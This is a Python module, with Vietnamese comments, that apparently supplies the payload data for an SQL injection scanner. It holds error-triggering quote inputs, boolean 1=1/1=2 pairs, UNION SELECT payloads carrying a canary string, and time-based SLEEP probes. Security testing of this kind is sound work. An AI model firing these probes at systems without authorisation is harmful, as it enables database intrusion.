"""Kho test case — chỉ dữ liệu, không thực thi."""

from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True) # => tạo xong thì không thể sửa True
class ErrorCase:
    test_id: str
    name: str
    technique: str
    input_value: str


@dataclass(frozen=True)
class BooleanCase:
    test_id: str
    name: str
    technique: str
    true_value: str
    false_value: str


@dataclass(frozen=True)
class UnionCase:
    test_id: str
    name: str
    technique: str
    payload_template: str
    canary: str


@dataclass(frozen=True)
class TimingCase:
    test_id: str
    name: str
    technique: str
    input_value: str


def error_cases() -> list[ErrorCase]:
    return [
        ErrorCase("err_quote_single", "single quote", "error", "1'"),
        ErrorCase("err_quote_double", "double quote", "error", '1"'),
        ErrorCase("err_paren", "unbalanced paren", "error", "1')"),
        ErrorCase("err_backslash", "trailing backslash", "error", "1\\"),
    ]


def boolean_cases() -> list[BooleanCase]:
    return [
        BooleanCase(
            "bool_quoted",
            "quoted AND 1=1 / 1=2",
            "boolean",
            "1' AND '1'='1",
            "1' AND '1'='2",
        ),
        BooleanCase(
            "bool_numeric",
            "numeric AND 1=1 / 1=2",
            "boolean",
            "1 AND 1=1",
            "1 AND 1=2",
        ),
    ]


def union_cases(max_columns: int) -> list[UnionCase]:
    canary = "ztrongz_canary_9f2a"
    out: list[UnionCase] = []
    for n in range(1, max_columns + 1):
        items = [f"'{canary}'"] + ["NULL"] * (n - 1)
        payload = "1' UNION SELECT " + ",".join(items) + "-- -"
        out.append(
            UnionCase(
                test_id=f"union_{n}",
                name=f"union {n} column(s)",
                technique="union",
                payload_template=payload,
                canary=canary,
            )
        )
    return out


def timing_cases() -> list[TimingCase]:
    return [
        TimingCase("timing_sleep_1", "sleep 1 probe", "timing", "1' AND SLEEP(1)-- -"),
        TimingCase("timing_sleep_3", "sleep 3 probe", "timing", "1' AND SLEEP(3)-- -"),
    ]